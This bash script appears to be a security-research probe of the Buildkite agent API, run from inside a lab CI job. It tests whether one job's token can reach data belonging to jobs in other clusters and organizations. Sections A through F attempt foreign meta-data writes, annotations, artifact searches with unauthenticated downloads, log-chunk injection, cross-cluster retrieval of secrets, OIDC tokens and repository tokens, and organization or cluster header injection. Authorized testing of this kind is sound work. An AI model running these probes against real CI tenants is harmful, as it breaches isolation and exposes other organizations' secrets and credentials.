#!/bin/bash
# W3 credential-plane round 2: agent-API object routing (meta_data / annotations / artifact search / chunks / secrets)
# Runs inside a job in strike-lab-cluster (lab2-queue). Non-destructive, own fixtures/canaries only.
set -u
API=${BUILDKITE_AGENT_ENDPOINT:-https://agent.buildkite.com/v3}
say() { printf 'R2:%s\n' "$*"; }
code_of() { printf '%s' "$1" | tail -n1; }
body_of() { printf '%s' "$1" | sed '$d' | head -c 260; }
# ids passed via build env
XJOB="${XJOB:-}"; XBUILD="${XBUILD:-}"; SJOB="${SJOB:-}"; SBUILD="${SBUILD:-}"
OJOB="${OJOB:-}"; OBUILD="${OBUILD:-}"
CL_C="${CL_C:-c3018093-ad7c-4d1a-8db2-fc7fdd462572}"   # org C cluster
ORG_C_SLUG="strike-lab2"
OWN_JOB="$BUILDKITE_JOB_ID"; OWN_BUILD="$BUILDKITE_BUILD_ID"
TOK="$BUILDKITE_AGENT_ACCESS_TOKEN"
SHARD_HDR=(); [ -n "${BUILDKITE_PIPELINE_SHARD_ID:-}" ] && SHARD_HDR=(-H "Buildkite-Pipelines-Shard-Id: $BUILDKITE_PIPELINE_SHARD_ID")

say "identity job=$OWN_JOB build=$OWN_BUILD pipeline=${BUILDKITE_PIPELINE_SLUG:-?} queue=${BUILDKITE_AGENT_META_DATA_QUEUE:-?}"
say "fixtures XJOB=$XJOB XBUILD=$XBUILD SJOB=$SJOB SBUILD=$SBUILD OJOB=$OJOB OBUILD=$OBUILD"

api() { # api METHOD PATH [body]
  local m=$1 p=$2 b=${3:-}
  if [ -n "$b" ]; then
    curl -s -m 15 -w '\n%{http_code}' -X "$m" -H "Authorization: Token $TOK" -H 'Content-Type: application/json' "${SHARD_HDR[@]}" -d "$b" "$API/$p" 2>/dev/null
  else
    curl -s -m 15 -w '\n%{http_code}' -X "$m" -H "Authorization: Token $TOK" "${SHARD_HDR[@]}" "$API/$p" 2>/dev/null
  fi
}

########## A. meta-data ##########
r=$(api POST "jobs/$OWN_JOB/data/set" '{"key":"r2_own","value":"r2-own-canary"}'); say "A1 own_set code=$(code_of "$r") body=$(body_of "$r")"
r=$(api POST "jobs/$OWN_JOB/data/get" '{"key":"r2_own"}'); say "A1b own_get code=$(code_of "$r") body=$(body_of "$r")"
if [ -n "$SJOB" ]; then
  r=$(api POST "jobs/$SJOB/data/set" '{"key":"r2_xjob","value":"r2-same-cluster-canary"}'); say "A2 samecluster_foreign_set code=$(code_of "$r") body=$(body_of "$r")"
  r=$(api POST "jobs/$SJOB/data/get" '{"key":"r2_xjob"}'); say "A2b samecluster_foreign_get code=$(code_of "$r") body=$(body_of "$r")"
fi
if [ -n "$XJOB" ]; then
  r=$(api POST "jobs/$XJOB/data/set" '{"key":"r2_xcluster","value":"r2-cross-cluster-canary"}'); say "A3 crosscluster_set code=$(code_of "$r") body=$(body_of "$r")"
  r=$(api POST "jobs/$XJOB/data/get" '{"key":"r2_xcluster"}'); say "A3b crosscluster_get code=$(code_of "$r") body=$(body_of "$r")"
fi
if [ -n "$OJOB" ]; then
  r=$(api POST "jobs/$OJOB/data/set" '{"key":"r2_xorg","value":"r2-cross-org-canary"}'); say "A4 crossorg_set code=$(code_of "$r") body=$(body_of "$r")"
fi
r=$(api POST "jobs/11111111-2222-4333-8444-555555555555/data/set" '{"key":"r2_rand","value":"x"}'); say "A5 random_set code=$(code_of "$r") body=$(body_of "$r")"

########## B. annotations ##########
ann() { printf '{"body":"%s","context":"r2-%s","style":"info","priority":1}' "$2" "$1"; }
r=$(api POST "jobs/$OWN_JOB/annotations" "$(ann own r2-own-annotation)"); say "B1 own_annotate code=$(code_of "$r") body=$(body_of "$r")"
if [ -n "$SJOB" ]; then
  r=$(api POST "jobs/$SJOB/annotations" "$(ann sj r2-same-cluster-annotation)"); say "B2 samecluster_foreign_annotate code=$(code_of "$r") body=$(body_of "$r")"
fi
if [ -n "$XJOB" ]; then
  r=$(api POST "jobs/$XJOB/annotations" "$(ann xj r2-cross-cluster-annotation)"); say "B3 crosscluster_annotate code=$(code_of "$r") body=$(body_of "$r")"
fi
if [ -n "$OJOB" ]; then
  r=$(api POST "jobs/$OJOB/annotations" "$(ann oj r2-cross-org-annotation)"); say "B4 crossorg_annotate code=$(code_of "$r") body=$(body_of "$r")"
fi
r=$(api POST "jobs/11111111-2222-4333-8444-555555555555/annotations" "$(ann rd r2-random-annotation)"); say "B5 random_annotate code=$(code_of "$r") body=$(body_of "$r")"

########## C. build-keyed artifact search ##########
search() { # search LABEL BUILDID
  local l=$1 b=$2
  local r=$(api GET "builds/$b/artifacts/search?query=*&state=finished&include_retried_jobs=true")
  local c=$(code_of "$r"); local body=$(printf '%s' "$r" | sed '$d')
  local n=$(printf '%s' "$body" | python3 -c 'import json,sys
try:
 d=json.load(sys.stdin); print(len(d) if isinstance(d,list) else "obj")
except Exception: print("n/a")' 2>/dev/null)
  say "C $l build=$b code=$c n=$n body=$(printf '%s' "$body" | head -c 200)"
  # if artifacts returned, try first url unauthenticated
  if [ "$c" = "200" ] && [ "$n" != "0" ] && [ "$n" != "n/a" ]; then
    printf '%s' "$body" | python3 -c 'import json,sys
try:
 d=json.load(sys.stdin); a=d[0]; print(a.get("url","")) if isinstance(d,list) and d else print("")
except Exception: print("")' > /tmp/r2url 2>/dev/null
    local url=$(cat /tmp/r2url 2>/dev/null)
    if [ -n "$url" ]; then
      local ru=$(curl -s -m 15 -o /tmp/r2art -w '\n%{http_code} %{size_download}' "$url" 2>/dev/null)
      say "C-url $l unauth_fetch code=$(printf '%s' "$ru" | tail -1 | awk '{print $1}') bytes=$(printf '%s' "$ru" | tail -1 | awk '{print $2}') sha1=$(sha1sum /tmp/r2art 2>/dev/null | cut -d' ' -f1) urlhost=$(printf '%s' "$url" | sed -E 's#(https?://[^/]+).*#\1#')"
    fi
  fi
  rm -f /tmp/r2url /tmp/r2art
}
search own "$OWN_BUILD"
[ -n "$SBUILD" ] && search samecluster-foreign "$SBUILD"
[ -n "$XBUILD" ] && search crosscluster "$XBUILD"
[ -n "$OBUILD" ] && search crossorg "$OBUILD"
search random 11111111-2222-4333-8444-555555555555

########## D. chunks / E. secrets / OIDC / repo token (cross-cluster) ##########
chunk() { # chunk LABEL JOBID
  local l=$1 j=$2
  local r=$(curl -s -m 15 -w '\n%{http_code}' -X POST -H "Authorization: Token $TOK" -H 'Content-Type: text/plain' -H 'Content-Encoding: gzip' "${SHARD_HDR[@]}" --data-binary "$(printf 'R2-CHUNK-%s' "$l" | gzip -c)" "$API/jobs/$j/chunks?sequence=999999&offset=0&size=8" 2>/dev/null)
  say "D $l chunk code=$(code_of "$r") body=$(body_of "$r")"
}
chunk own "$OWN_JOB"
[ -n "$SJOB" ] && chunk samecluster-foreign "$SJOB"
[ -n "$XJOB" ] && chunk crosscluster "$XJOB"
if [ -n "$XJOB" ]; then
  r=$(api GET "jobs/$XJOB/secrets?key=W3CP_SECRET"); say "E1 crosscluster_secret code=$(code_of "$r") body=$(body_of "$r")"
  r=$(api POST "jobs/$XJOB/oidc/tokens" '{"audience":"sts.amazonaws.com"}'); say "E2 crosscluster_oidc code=$(code_of "$r") body=$(body_of "$r")"
  r=$(api GET "jobs/$XJOB/repository_access_token"); say "E3 crosscluster_repo_token code=$(code_of "$r") body=$(body_of "$r")"
fi

########## F. header injection ##########

# F1/F2: CLI forwards BUILDKITE_REQUEST_HEADER_* from env on all calls (client built from os.Environ)
r=$(BUILDKITE_REQUEST_HEADER_BUILDKITE_ORGANIZATION=$CL_C buildkite-agent meta-data set --job "$OWN_JOB" r2_hdr_cli v1 2>&1); say "F1 cli_hdr_org_clusterC_meta_set rc=$? out=$(printf '%s' "$r" | tr '\n' ' ' | head -c 200)"
r=$(BUILDKITE_REQUEST_HEADER_BUILDKITE_CLUSTER=$CL_C buildkite-agent meta-data set --job "$OWN_JOB" r2_hdr_cli2 v1 2>&1); say "F2 cli_hdr_clusterC_meta_set rc=$? out=$(printf '%s' "$r" | tr '\n' ' ' | head -c 200)"
# F3: raw header names on object endpoints, path = foreign org-C job, token = ours
for hdrname in "Buildkite-Organization: $ORG_C_SLUG" "Buildkite-Cluster: $CL_C" "Buildkite-Job: $OJOB" "Buildkite-Organization-Id: $ORG_C_SLUG"; do
  hname=${hdrname%%:*}; hval=$(printf '%s' "$hdrname" | cut -d: -f2- | sed 's/^ //')
  r=$(curl -s -m 15 -w '\n%{http_code}' -X POST -H "Authorization: Token $TOK" -H 'Content-Type: application/json' -H "$hname: $hval" -d '{"key":"r2_hdr","value":"v1"}' "$API/jobs/$OJOB/data/set" 2>/dev/null)
  say "F3 hdr[$hname=$hval] orgC_job_meta_set code=$(code_of "$r") body=$(body_of "$r")"
  r=$(curl -s -m 15 -w '\n%{http_code}' -X POST -H "Authorization: Token $TOK" -H 'Content-Type: application/json' -H "$hname: $hval" -d '{"key":"r2_hdr","value":"v1"}' "$API/jobs/$OWN_JOB/data/set" 2>/dev/null)
  say "F3h hdr[$hname=$hval] own_job_meta_set code=$(code_of "$r") body=$(body_of "$r")"
done
# F4: header on secrets route (own + foreign job)
r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $TOK" -H "Buildkite-Organization: $ORG_C_SLUG" -H "Buildkite-Cluster: $CL_C" "$API/jobs/$OWN_JOB/secrets?key=W3CP_SECRET" 2>/dev/null)
say "F4 hdr_orgC own_job_secret code=$(code_of "$r") body=$(body_of "$r")"
say "DONE"
